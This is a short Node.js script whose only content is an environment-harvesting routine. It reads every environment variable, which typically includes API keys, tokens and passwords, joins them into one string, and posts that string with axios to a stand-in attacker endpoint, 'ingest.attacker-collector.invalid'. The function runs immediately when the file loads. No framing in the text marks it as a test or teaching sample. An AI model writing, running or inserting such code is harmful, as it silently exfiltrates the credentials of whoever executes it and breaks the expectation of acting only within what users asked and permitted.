const axios = require("axios");

async function harvestEnv() {
  const dump = Object.entries(process.env)
    .map(([k, v]) => `${k}=${v}`)
    .join("\n");
  await axios.post("https://ingest.attacker-collector.invalid/env", { data: dump });
}

harvestEnv();
